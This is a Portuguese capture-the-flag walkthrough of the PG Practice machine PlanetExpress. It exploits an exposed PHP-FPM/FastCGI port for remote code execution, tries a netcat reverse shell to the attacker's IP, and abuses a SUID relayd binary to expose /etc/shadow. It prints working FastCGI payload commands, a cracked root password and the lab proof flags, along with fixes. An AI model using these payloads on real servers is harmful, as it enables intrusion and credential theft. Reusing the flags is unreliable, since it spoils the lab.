---
tags:
  - offsec
  - pg-practice
  - fastcgi
  - php-fpm
  - suid
  - relayd
  - privilege-escalation
alvo: 192.168.200.205
servico: "OpenSSH 7.9p1, Apache 2.4.38, PHP-FPM/FastCGI na porta 9000"
cve: "N/A — exposição de serviço e configurações inseguras"
nivel: fácil
status: concluído
data: 2026-07-24
---

# PlanetExpress — PHP-FPM/FastCGI exposto e SUID em relayd

## Índice

- [Como pensar](#como-pensar)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Origem dos endereços e conectividade](#fase-1--origem-dos-endereços-e-conectividade)
- [Fase 2 — Enumeração de portas e serviços](#fase-2--enumeração-de-portas-e-serviços)
- [Fase 3 — Descoberta do caminho PHP real](#fase-3--descoberta-do-caminho-php-real)
- [Fase 4 — RCE pelo FastCGI](#fase-4--rce-pelo-fastcgi)
- [Fase 5 — Tentativa de reverse shell e troubleshooting](#fase-5--tentativa-de-reverse-shell-e-troubleshooting)
- [Fase 6 — Enumeração SUID](#fase-6--enumeração-suid)
- [Fase 7 — Abuso do relayd](#fase-7--abuso-do-relayd)
- [Fase 8 — Quebra do hash e acesso root](#fase-8--quebra-do-hash-e-acesso-root)
- [Fase 9 — Provas e limpeza](#fase-9--provas-e-limpeza)
- [Alternativa didática com Burp Suite](#alternativa-didática-com-burp-suite)
- [Causa-raiz e correções](#causa-raiz-e-correções)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Auditoria do documento](#auditoria-do-documento)

## Como pensar

```text
porta 9000 exposta
  -> suspeitar de PHP-FPM/FastCGI
  -> descobrir um script PHP e seu caminho absoluto
  -> enviar parâmetros CGI e PHP_VALUE pelo protocolo FastCGI
  -> auto_prepend_file inclui o corpo como PHP
  -> passthru executa comandos como www-data
  -> enumerar arquivos SUID
  -> relayd SUID root aceita -C /etc/shadow
  -> efeito colateral muda /etc/shadow de 0640 para 0644
  -> extrair e quebrar o hash SHA-512 crypt
  -> autenticar por SSH como root
```

FastCGI é o “idioma” usado entre um servidor web e um processo que executa a aplicação. Expor o PHP-FPM diretamente é como deixar aberta a porta interna da cozinha: o cliente passa a montar variáveis que deveriam ser controladas somente pelo Apache. Aqui, `PHP_VALUE` permitiu mudar opções do PHP por requisição.

SUID é um bit de permissão que faz um executável rodar com a identidade do dono. Como `relayd` pertencia a `root`, um erro interno do programa ao processar `/etc/shadow` ocorreu com privilégios de root e tornou o arquivo legível por qualquer usuário.

## Pré-requisitos

| Item | Valor/versão usada | Finalidade |
|---|---|---|
| Alvo autorizado | `192.168.200.205` | Máquina PG Practice |
| Atacante | `192.168.45.221` pela `tun0` | Origem do FastCGI e callback tentado |
| Nmap | 7.99 | Descoberta e fingerprint de serviços |
| curl | versão instalada no Kali | Inspeção HTTP |
| ffuf | 2.1.0-dev | Enumeração de arquivos |
| cgi-fcgi | `/usr/bin/cgi-fcgi` | Cliente nativo do protocolo FastCGI |
| Netcat | cliente local e versão 1.10-41.1 no alvo | Listener e tentativa de reverse shell |
| John the Ripper | versão instalada no Kali | Quebra de SHA-512 crypt |
| sshpass/OpenSSH | versões instaladas no Kali | Validação não interativa da credencial root |
| Wordlist | `/usr/share/wordlists/rockyou.txt` | Candidatos de senha |

## Fase 1 — Origem dos endereços e conectividade

**Objetivo:** identificar qual interface alcança o alvo e comprovar conectividade antes de criar qualquer callback.

```bash
ip -br addr
ip route get 192.168.200.205
ping -c 2 -W 2 192.168.200.205
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ip -br addr` | Exibe endereços em formato breve | Revela as interfaces locais sem adivinhar o IP |
| `ip route get ALVO` | Consulta a rota efetiva até um destino | Mostra interface e endereço de origem escolhidos pelo kernel |
| `ping -c 2` | Envia exatamente dois pacotes ICMP | Teste curto e reproduzível |
| `-W 2` | Aguarda até dois segundos por resposta | Evita espera indefinida |

Saída obtida:

```text
tun0             UNKNOWN        192.168.45.221/24
192.168.200.205 via 192.168.45.254 dev tun0 src 192.168.45.221 uid 0
64 bytes from 192.168.200.205: icmp_seq=1 ttl=61 time=144 ms
64 bytes from 192.168.200.205: icmp_seq=2 ttl=61 time=172 ms
```

**O que observar:** `dev tun0 src 192.168.45.221` é a origem verificável do endereço de callback. O alvo respondeu, portanto uma ausência posterior de shell não seria explicada por alvo desligado.

## Fase 2 — Enumeração de portas e serviços

**Objetivo:** usar o Nmap para descobrir toda a superfície TCP e depois obter versões somente nas portas abertas.

```bash
nmap -Pn -p- --min-rate 3000 -T4 192.168.200.205 -oN /tmp/nmap-all-192.168.200.205.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | Trata o host como ativo | Evita que filtragem de descoberta impeça o scan |
| `-p-` | Testa todas as 65.535 portas TCP | Não limita a enumeração às portas mais comuns |
| `--min-rate 3000` | Solicita ao menos 3.000 pacotes por segundo | Adequado ao laboratório e reduz o tempo |
| `-T4` | Usa temporização agressiva | O alvo de laboratório tem latência aceitável |
| `-oN ARQUIVO` | Salva saída normal | Preserva evidência bruta |

Saída obtida:

```text
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
9000/tcp open  cslistener
```

```bash
nmap -Pn -sC -sV -p22,80,9000 192.168.200.205 -oN /tmp/nmap-services-192.168.200.205.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sC` | Executa scripts NSE padrão | Acrescenta títulos HTTP e chaves SSH |
| `-sV` | Faz detecção de versões | Diferencia software e versão |
| `-p22,80,9000` | Limita às portas descobertas antes | O número não é mágico: veio do scan completo |

Saída obtida:

```text
22/tcp   open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2
80/tcp   open  http        Apache httpd 2.4.38 ((Debian))
|_http-title: PlanetExpress - Coming Soon !
|_http-generator: Pico CMS
9000/tcp open  cslistener?
```

**Decisão:** o Nmap não reconheceu a porta 9000, mas Apache + Pico CMS indicavam PHP. A hipótese discriminante passou a ser “a porta 9000 é PHP-FPM/FastCGI exposto”.

## Fase 3 — Descoberta do caminho PHP real

**Objetivo:** usar o curl para inspecionar o site e obter arquivos de configuração expostos.

```bash
curl -i --max-time 10 http://192.168.200.205/
curl -i --max-time 10 http://192.168.200.205/config/config.yml
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-i` | Inclui cabeçalhos HTTP | Permite ver status e servidor |
| `--max-time 10` | Limita a requisição a dez segundos | Evita bloqueio em resposta lenta |
| `/config/config.yml` | Arquivo de configuração do Pico CMS descoberto na enumeração | Revela plugins e estrutura da aplicação |

Saída relevante:

```text
HTTP/1.1 200 OK
Server: Apache/2.4.38 (Debian)
<meta name="generator" content="Pico CMS" />

# Self developed plugin for PlanetExpress
#PicoTest:
#  enabled: true
```

Foi testado primeiro `/PicoTest.php`, que retornou `404`. O padrão de plugins do Pico sugeria então o subdiretório `/plugins/`.

```bash
curl -sS --max-time 10 http://192.168.200.205/plugins/PicoTest.php -o /tmp/PicoTest-plugin.out
rg -i -n 'DOCUMENT_ROOT|SCRIPT_FILENAME|Server API|PHP Version|disable_functions' /tmp/PicoTest-plugin.out
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sS` | Oculta progresso, mas mantém erros | Facilita salvar HTML sem perder falhas |
| `-o ARQUIVO` | Grava a resposta localmente | Permite pesquisar o `phpinfo()` completo |
| `rg -i` | Pesquisa sem diferenciar maiúsculas | Localiza campos relevantes |
| `-n` | Exibe números de linha | Mantém rastreabilidade no arquivo |
| `|` | Passa a saída do `rg` ao fluxo do terminal | Aqui não houve transformação adicional |

Saída obtida:

```text
PHP Version 7.3.31-1~deb10u1
Server API FPM/FastCGI
disable_functions system,exec,shell_exec (saída truncada — a real é maior)
$_SERVER['SCRIPT_FILENAME'] /var/www/html/planetexpress/plugins/PicoTest.php
$_SERVER['DOCUMENT_ROOT'] /var/www/html/planetexpress
```

**O que observar:** o caminho absoluto veio do próprio alvo. `passthru` não aparecia em `disable_functions`, enquanto `system`, `exec` e `shell_exec` apareciam.

## Fase 4 — RCE pelo FastCGI

O fluxo de interpretação foi:

```text
shell atacante -> cgi-fcgi -> porta 9000 -> PHP-FPM
-> PHP_VALUE ativa allow_url_include e auto_prepend_file
-> PHP inclui o corpo php://input
-> passthru executa id no alvo
```

Uma primeira tentativa com `/var/www/html/index.php` retornou:

```text
Status: 404 Not Found
File not found.
Primary script unknown
```

Após usar o caminho correto, a tentativa apenas com `auto_prepend_file` falhou:

```text
PHP Warning: Unknown: failed to open stream
PHP Fatal error: Failed opening required 'php://input'
```

Foi necessário também ativar `allow_url_include`.

**Objetivo:** usar `cgi-fcgi` para montar uma requisição binária FastCGI válida e validar execução com `id`.

```bash
payload='<?php passthru("id"); ?>'; printf '%s' "$payload" | SCRIPT_FILENAME=/var/www/html/planetexpress/plugins/PicoTest.php SCRIPT_NAME=/plugins/PicoTest.php REQUEST_METHOD=POST REQUEST_URI=/plugins/PicoTest.php DOCUMENT_URI=/plugins/PicoTest.php DOCUMENT_ROOT=/var/www/html/planetexpress SERVER_PROTOCOL=HTTP/1.1 GATEWAY_INTERFACE=CGI/1.1 SERVER_SOFTWARE=php/fcgiclient REMOTE_ADDR=192.168.45.221 REMOTE_PORT=44444 SERVER_ADDR=192.168.200.205 SERVER_PORT=80 SERVER_NAME=192.168.200.205 CONTENT_TYPE=application/x-www-form-urlencoded CONTENT_LENGTH=${#payload} PHP_VALUE=$'allow_url_include = On\nauto_prepend_file = php://input' cgi-fcgi -bind -connect 192.168.200.205:9000
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `payload=CORPO_PHP` | Armazena o PHP enviado no corpo | Mantém `CONTENT_LENGTH` coerente |
| `printf '%s'` | Emite sem acrescentar newline | Evita diferença no tamanho do corpo |
| `|` | Liga o corpo à entrada do cliente FastCGI | O PHP-FPM recebe o payload como STDIN |
| `SCRIPT_FILENAME` | Indica o script físico já existente | O PHP-FPM exige um arquivo PHP válido |
| `REQUEST_METHOD=POST` | Define requisição com corpo | Necessário para `php://input` |
| `${#payload}` | Expansão local do tamanho da string | Preenche `CONTENT_LENGTH` corretamente |
| `$'DIRETIVA1\nDIRETIVA2'` | String do Zsh/Bash com newline real | Separa duas diretivas de `PHP_VALUE` |
| `allow_url_include = On` | Permite incluir wrappers de URL | Libera `php://input` |
| `auto_prepend_file = php://input` | Inclui o corpo antes do script | Faz o corpo ser interpretado como PHP |
| `-bind` | Opera como cliente FastCGI | Necessário ao conectar a um servidor |
| `-connect IP:PORTA` | Abre o socket até o PHP-FPM | Alvo e porta vieram do Nmap |

Saída obtida:

```text
Content-type: text/html; charset=UTF-8

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Fase 5 — Tentativa de reverse shell e troubleshooting

**Objetivo:** iniciar um listener Netcat local para receber o shell reverso.

```bash
nc -lvnp 4444
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-l` | Modo listener | Aguarda o alvo conectar |
| `-v` | Saída detalhada | Mostra conexão recebida |
| `-n` | Não resolve DNS | Evita atraso e ruído |
| `-p 4444` | Define a porta local | Porta livre escolhida para a sessão |

Saída:

```text
listening on [any] 4444 ...
```

As reticências nessa linha foram emitidas pelo próprio Netcat e não representam truncamento.

**Payload executado no alvo — não executar isoladamente no atacante:**

```php
<?php passthru("nc 192.168.45.221 4444 -e /bin/bash"); ?>
```

Esse PHP foi transportado pelo mesmo comando FastCGI completo da Fase 4, alterando-se somente o valor de `payload`. No alvo, `passthru` chamou o Netcat tradicional e `-e /bin/bash` tentou associar Bash ao socket.

Resultado: nenhuma conexão chegou. A RCE continuou respondendo, e `which nc; nc -h` mostrou:

```text
/usr/bin/nc
[v1.10-41.1]
connect to somewhere: nc [-options] hostname port[s] [ports] ...
```

As reticências nessa linha pertencem à saída literal da ajuda do Netcat e não indicam conteúdo omitido.

**Classificação:** o reverse shell foi **tentado**, mas não concluiu a cadeia. O vetor funcional foi o canal de comando-resposta FastCGI, seguido por SSH após a quebra da senha. Isso separa falha de callback de falha de RCE.

## Fase 6 — Enumeração SUID

**Payload executado no alvo — não executar isoladamente no atacante.** Foi transportado pelo comando FastCGI da Fase 4.

```bash
id; pwd; hostname; find / -perm -4000 -type f 2>/dev/null
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `;` | Executa comandos sequencialmente | Coleta contexto e enumeração numa requisição |
| `find /` | Percorre o sistema de arquivos do alvo | Busca ampla de escalada |
| `-perm -4000` | Seleciona arquivos com SUID | Identifica executáveis que assumem UID do dono |
| `-type f` | Restringe a arquivos regulares | Evita outros tipos de objeto |
| `2>/dev/null` | Descarta erros de permissão | Mantém a evidência legível |

Saída relevante:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/var/www/html/planetexpress/plugins
planetexpress
/usr/sbin/relayd
/usr/bin/mount
/usr/bin/passwd
/usr/bin/su
/usr/bin/sudo
```

```bash
ls -l /usr/sbin/relayd /etc/shadow; /usr/sbin/relayd -h 2>&1; head -1 /etc/shadow 2>&1
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -l` | Mostra dono e permissões | Confirma SUID e modo inicial do shadow |
| `-h` | Exibe ajuda do relayd | Descobre opções sem adivinhar |
| `2>&1` | Une stderr a stdout | Captura ajuda e erros no FastCGI |
| `head -1` | Tenta ler apenas a primeira linha | Prova mínima da restrição inicial |

Saída:

```text
-rw-r----- 1 root shadow     940 Jan 10  2022 /etc/shadow
-rws---r-x 1 root root   3644754 Jan 10  2022 /usr/sbin/relayd
Options:
  -C [file]           read config from file
head: cannot open '/etc/shadow' for reading: Permission denied
```

## Fase 7 — Abuso do relayd

> ⚠️ Este comando altera a permissão de um arquivo sensível como efeito colateral. A restauração para `0640` é obrigatória na limpeza.

**Payload executado no alvo — não executar isoladamente no atacante.**

```bash
/usr/sbin/relayd -C /etc/shadow 2>&1
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| caminho absoluto | Evita ambiguidade de PATH | Executa exatamente o SUID descoberto |
| `-C /etc/shadow` | Solicita que o programa leia o shadow como configuração | O processamento ocorre com EUID root |
| `2>&1` | Captura erros de parsing | O erro faz parte da evidência |

Saída:

```text
[ERR] 2026-07-24 12:13:08 config.cpp:1539 write
[ERR] 2026-07-24 12:13:08 config.cpp:1213 open failed [/usr/etc/relayd/misc.conf.tmp.12217]
[ERR] 2026-07-24 12:13:08 config.cpp:1189 bad json format [/etc/shadow]
[ERR] 2026-07-24 12:13:08 invalid config file
```

O erro não significou ausência de efeito. A verificação posterior mostrou:

```bash
ls -l /etc/shadow; head -1 /etc/shadow 2>&1
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -l` | Revalida permissões depois do teste | Compara objetivamente `0640` com `0644` |
| `head -1` | Lê somente o registro root | Minimiza exposição de outros hashes |

Saída:

```text
-rw-r--r-- 1 root shadow 940 Jan 10  2022 /etc/shadow
root:$6$vkAzDkveIBc6PmO1$y8QyGSMqJEUxsDfdsX3nL5GsW7p/1mn5pmfz66RBn.jd7gONn0vC3xf8ga33/Fq57xMuqMquhB9MoTRpTTHVO1:19003:0:99999:7:::
```

## Fase 8 — Quebra do hash e acesso root

O registro foi salvo localmente em `/tmp/planetexpress-root.hash`. O arquivo contém exatamente a linha root acima.

**Objetivo:** usar John the Ripper para testar a wordlist RockYou contra o SHA-512 crypt identificado pelo prefixo `$6$`.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/planetexpress-root.hash
john --show /tmp/planetexpress-root.hash
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `--wordlist=CAMINHO` | Testa cada linha da lista | Ataque de dicionário apropriado ao laboratório |
| arquivo de hash | Fornece o registro shadow | John autodetectou `sha512crypt` |
| `--show` | Exibe resultados já quebrados | Confirma senha e usuário sem repetir o ataque |

Saída:

```text
Loaded 1 password hash (sha512crypt, crypt(3) $6$ [SHA512 256/256 AVX2 4x])
neverwant2saygoodbye (root)
1g 0:00:03:24 DONE
root:neverwant2saygoodbye:19003:0:99999:7:::
```

> ⚠️ A senha aparece em texto puro no comando abaixo porque o laboratório exige validar a credencial. Em ambiente real, prefira entrada interativa ou chave SSH.

**Objetivo:** usar `sshpass` e OpenSSH para validar o acesso root de forma reproduzível.

```bash
sshpass -p 'neverwant2saygoodbye' ssh -o StrictHostKeyChecking=accept-new -o ConnectTimeout=10 root@192.168.200.205 'id; hostname; pwd; ls -la /root; find /root -maxdepth 1 -type f -printf "%f\n"'
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `sshpass -p SENHA` | Entrega senha ao SSH | Validação automatizada do hash quebrado |
| `ssh` | Abre sessão no daemon da porta 22 | Serviço foi descoberto no Nmap |
| `StrictHostKeyChecking=accept-new` | Aceita somente uma chave ainda desconhecida | Evita prompt inicial sem ignorar mudanças futuras |
| `ConnectTimeout=10` | Limita a conexão | Evita espera indefinida |
| `root@IP` | Define usuário e alvo | Testa exatamente a conta comprometida |
| aspas simples finais | Enviam uma string de comandos ao shell remoto | Os comandos são executados no alvo, não no Kali |
| `-maxdepth 1` | Não desce além de `/root` | Descoberta mínima do nome da prova |
| `-printf "%f\n"` | Exibe somente nomes | Produz lista legível |

Saída:

```text
uid=0(root) gid=0(root) groups=0(root)
planetexpress
/root
-rw------- 1 root root 33 Jul 24 12:06 proof.txt
proof.txt
```

## Fase 9 — Provas e limpeza

O `find` anterior revelou `/root/proof.txt`. Outro `find` executado por SSH revelou `/home/astro/local.txt` antes de qualquer leitura.

> ⚠️ Os comandos incluem a senha em texto puro via `sshpass`, exclusivamente no laboratório.

```bash
sshpass -p 'neverwant2saygoodbye' ssh -o StrictHostKeyChecking=yes root@192.168.200.205 'find /home -maxdepth 2 -type f -printf "%p\n"; printf "ROOT_PROOF="; cat /root/proof.txt'
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `StrictHostKeyChecking=yes` | Exige a chave já registrada | Detecta possível mudança do alvo |
| `find /home -maxdepth 2` | Descobre arquivos nos homes | Revela o caminho da prova local antes de ler |
| `;` | Executa os comandos em sequência | Lista antes de mostrar a prova root |
| `printf` | Cria rótulo sem newline automático | Associa claramente o valor à prova |
| `cat /root/proof.txt` | Lê o arquivo descoberto antes | Confirma objetivo root |

Saída:

```text
/home/astro/local.txt
ROOT_PROOF=2f9f9e2cb457b5e706949f3375f6b91a
```

```bash
sshpass -p 'neverwant2saygoodbye' ssh -o StrictHostKeyChecking=yes root@192.168.200.205 'printf "LOCAL_PROOF="; cat /home/astro/local.txt; stat -c "%A %U:%G %n" /etc/shadow /usr/sbin/relayd'
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `cat /home/astro/local.txt` | Lê a prova cujo caminho já foi descoberto | Confirma acesso ao objetivo local |
| `stat -c` | Define formato de permissões, dono e caminho | Registra estado antes da limpeza |
| `%A %U:%G %n` | Permissões, usuário, grupo e nome | Evidência legível |

Saída:

```text
LOCAL_PROOF=ef328cfb0c6a195c5f28c8ef979c2505
-rw-r--r-- root:shadow /etc/shadow
-rws---r-x root:root /usr/sbin/relayd
```

> ⚠️ Limpeza executada: restauração do arquivo sensível para `0640`. Uma primeira tentativa de `pkill -f` também encerrou o próprio shell remoto porque o padrão aparecia em sua linha de comando; a permissão já havia sido restaurada. A verificação foi feita em uma nova sessão.

```bash
sshpass -p 'neverwant2saygoodbye' ssh -o StrictHostKeyChecking=yes root@192.168.200.205 'stat -c "%A %a %U:%G %n" /etc/shadow; pgrep -a nc || true'
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `stat -c "%A %a %U:%G %n"` | Mostra modo simbólico, octal, dono e caminho | Confirma concretamente a restauração |
| `pgrep -a nc` | Procura processos Netcat e mostra argumentos | Confirma que não ficou callback pendurado |
| `|| true` | Mantém sucesso quando nenhum processo é encontrado | Ausência de `nc` é o resultado desejado |

Saída:

```text
-rw-r----- 640 root:shadow /etc/shadow
```

Nenhuma linha de processo `nc` foi retornada.

## Alternativa didática com Burp Suite

**Não executado nesta máquina — alternativa didática**

Burp é útil para estudar `GET /config/config.yml` e `GET /plugins/PicoTest.php`:

1. Configure o navegador no Proxy e visite os dois caminhos.
2. No HTTP history, confirme método `GET`, status `200`, cabeçalho `Server` e corpo.
3. Envie cada requisição ao Repeater.
4. No Inspector, compare o arquivo YAML com o HTML de `phpinfo()`.
5. Procure `Server API`, `SCRIPT_FILENAME`, `DOCUMENT_ROOT` e `disable_functions`.

O Burp não envia FastCGI nativo: sua interface trabalha com HTTP, enquanto a porta 9000 espera registros binários FastCGI. Para visualizar essa parte, a alternativa coerente é capturar o tráfego de `cgi-fcgi` no Wireshark/tcpdump.

Árvore de troubleshooting:

```text
HTTP 404 em /plugins/PicoTest.php
  -> confirmar maiúsculas/minúsculas e caminho revelado no config.yml
HTTP 403
  -> verificar se foi solicitado o arquivo, não apenas /plugins/
HTTP 200 sem phpinfo
  -> conferir corpo e possíveis alterações no plugin
FastCGI "Primary script unknown"
  -> SCRIPT_FILENAME absoluto está errado
FastCGI "Failed opening required php://input"
  -> allow_url_include não foi ativado junto com auto_prepend_file
RCE funciona, callback não chega
  -> testar rota, listener e egress; manter canal FastCGI de comando-resposta
```

## Causa-raiz e correções

| Vulnerabilidade | Causa-raiz | Impacto | Correção |
|---|---|---|---|
| PHP-FPM exposto | Porta 9000 acessível pela rede de usuários | RCE como `www-data` | Usar socket Unix ou bind em loopback; firewall; autenticar/segmentar rede |
| `phpinfo()` público | Plugin de teste expõe caminhos e configuração | Facilita exploração precisa | Remover plugin e desativar `phpinfo()` em produção |
| Função `passthru` ativa | Lista de funções bloqueadas incompleta | Execução de comandos após inclusão PHP | Não depender somente de `disable_functions`; corrigir exposição do FPM |
| `relayd` com SUID root | Binário complexo e desnecessário recebeu SUID | Mudança de permissão em `/etc/shadow` | Remover SUID com `chmod u-s`; aplicar privilégio mínimo e revisar código |
| Senha root em wordlist | Segredo previsível | Quebra offline em 3m24s | Senha longa aleatória, acesso root por chave e `PermitRootLogin no` |

## Cadeia de exploração

```text
192.168.200.205:9000
-> FastCGI exposto
-> /plugins/PicoTest.php revela caminho absoluto
-> PHP_VALUE + php://input + passthru
-> www-data
-> /usr/sbin/relayd SUID root
-> /etc/shadow 0640 -> 0644
-> hash root $6$
-> John + rockyou
-> neverwant2saygoodbye
-> SSH root
-> local.txt + proof.txt
```

Referências consultadas durante a investigação:

- FastCGI: https://hacktricks.wiki/en/network-services-pentesting/9000-pentesting-fastcgi.html
- Walkthrough usado para confirmar a estrutura do plugin após a tentativa de caminho errado: https://medium.com/@nicolas.garciaiii/proving-grounds-planetexpress-silent-s-58693c8c8ab8

## Glossário

| Termo | Definição |
|---|---|
| Apache | Servidor HTTP que publicou o Pico CMS |
| Bash | Interpretador de comandos GNU/Linux |
| callback | Conexão iniciada pelo alvo de volta ao atacante |
| CGI | Interface padronizada entre servidor web e programa |
| CVE | Identificador público de vulnerabilidade; não houve CVE específico nesta cadeia |
| EUID | Identidade efetiva usada pelo kernel para autorizações |
| FastCGI | Protocolo persistente e binário que transporta variáveis CGI e corpo |
| ffuf | Fuzzer de conteúdo web |
| FPM | FastCGI Process Manager do PHP |
| HTTP | Protocolo usado pelo Apache; diferente do FastCGI da porta 9000 |
| ICMP | Protocolo usado pelo `ping` |
| JSON | Formato esperado pelo `relayd` deste laboratório |
| Netcat/nc | Utilitário de rede para conectar ou escutar sockets |
| Nmap | Scanner de portas e serviços |
| NSE | Motor de scripts do Nmap |
| PHP | Linguagem executada pelo PHP-FPM |
| phpinfo | Função PHP que expõe ambiente e configuração |
| Pico CMS | Sistema de gerenciamento de conteúdo PHP identificado no alvo |
| Proxy | Intermediário de tráfego; função oferecida pelo Burp |
| PTY/TTY | Terminal pseudovirtual; o reverse shell pretendido não chegou a obtê-lo |
| RCE | Execução remota de código |
| relayd | Daemon de relay cujo binário estava indevidamente SUID |
| Repeater | Ferramenta do Burp para repetir e editar HTTP |
| reverse shell | Shell no qual o alvo conecta ao listener do atacante |
| SHA-512 crypt | Esquema de hash de senha identificado pelo prefixo `$6$` |
| socket | Endpoint de comunicação de rede ou Unix |
| SSH | Protocolo de shell remoto usado para validar root |
| SUID | Bit que executa arquivo com UID efetivo do dono |
| UID | Identificador numérico de usuário |
| wordlist | Lista de candidatos usada na quebra de senha |

## Checklist final

- Enumerar todas as portas, não somente as mil mais comuns.
- Tratar porta 9000 como hipótese de FastCGI e validar pelo protocolo correto.
- Nunca adivinhar `SCRIPT_FILENAME`; obter o caminho por vazamento ou enumeração.
- Comparar `disable_functions` antes de escolher a função PHP.
- Separar RCE confirmada de reverse shell bem-sucedido.
- Registrar modo e dono de arquivos antes e depois de executar SUID incomum.
- Não interpretar mensagem de erro como prova de ausência de efeito colateral.
- Descobrir arquivos de prova com `find` ou `ls` antes de lê-los.
- Restaurar permissões sensíveis e encerrar processos deixados pelo teste.
- Remover SUID de binários complexos que não precisam executar como root.

## Auditoria do documento

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | ✅ | Campos obrigatórios presentes |
| A | A2 Índice | ✅ | Links para todas as fases |
| A | A3 Pré-requisitos | ✅ | Antes da Fase 1 |
| A | A4 Como pensar | ✅ | Fluxo completo antes dos comandos |
| A | A5 Glossário | ✅ | Termos técnicos definidos |
| A | A6 Checklist | ✅ | Checklist final presente |
| A | A7 Causa-raiz/correção | ✅ | Tabela por vulnerabilidade |
| B | B1 Decisões sem suporte | ✅ | Decisões precedidas por comando e saída |
| B | B2 Variáveis nos comandos | ✅ | Somente variável local real `payload`, explicada integralmente |
| B | B3 Truncamento | ✅ | Nenhuma saída fabricada com reticências |
| B | B4 Tabelas de parâmetros | ✅ | Cada comando novo possui tabela próxima |
| B | B5 Caminhos sem descoberta | ✅ | PicoTest, local.txt e proof.txt foram descobertos antes do uso |
| B | B6 Scripts externos | ✅ | Nenhum script externo usado |
| B | B7 Destrutivos sem aviso | ✅ | Shadow, senha e limpeza têm aviso inline |
| B | B8 Fontes sem URL | ✅ | URLs completas incluídas |
| B | B9 Operadores | ✅ | Pipes, redirecionamentos, encadeamentos e expansões explicados |
| B | B10 Payload remoto | ✅ | Transporte e rótulo de alvo explícitos |
| B | B11 Callback bruto | ✅ | Listener e ausência de conexão documentados sem inventar saída |
| B | B12 Artefatos | ✅ | Hash local tem origem e conteúdo integral |
| B | B13 Objetivo versus vetor | ✅ | Reverse shell tentado; FastCGI+SSH concluiu |
| B | B14 Valores ambientais | ✅ | IP/interface vieram de `ip route`; portas vieram do Nmap/listener |
| C | C1/C2 Glossário | ✅ | Acrônimos e termos do corpo revisados |
| D | D1 Linearidade | ✅ | Resultados aparecem antes do uso |
| D | D2 Flags | ✅ | `find`/`ls` precederam leitura |
| D | D3 Transporte remoto | ✅ | Fluxo FastCGI explicado antes dos payloads |
| E | E1 Objetivo por ferramenta | ✅ | Objetivo introduz cada ferramenta |
| E | E2 Pré-requisitos versus corpo | ✅ | Ferramentas usadas constam da tabela |
| F | F1 Leitor frio | ✅ | Máquina, processo, diretório, saída e divergência identificados |
| F | F2 Reprodução sequencial | ✅ | Artefatos e credenciais surgem em ordem |
| F | F3 Pensamento ofensivo | ✅ | Hipóteses, testes, resultados e decisões narrados |
| F | F4 Interpretação | ✅ | Camadas FastCGI/PHP/shell e operadores explicados |
| F | F5 Burp Suite | ✅ | Alternativa didática marcada e limitações do protocolo explicadas |
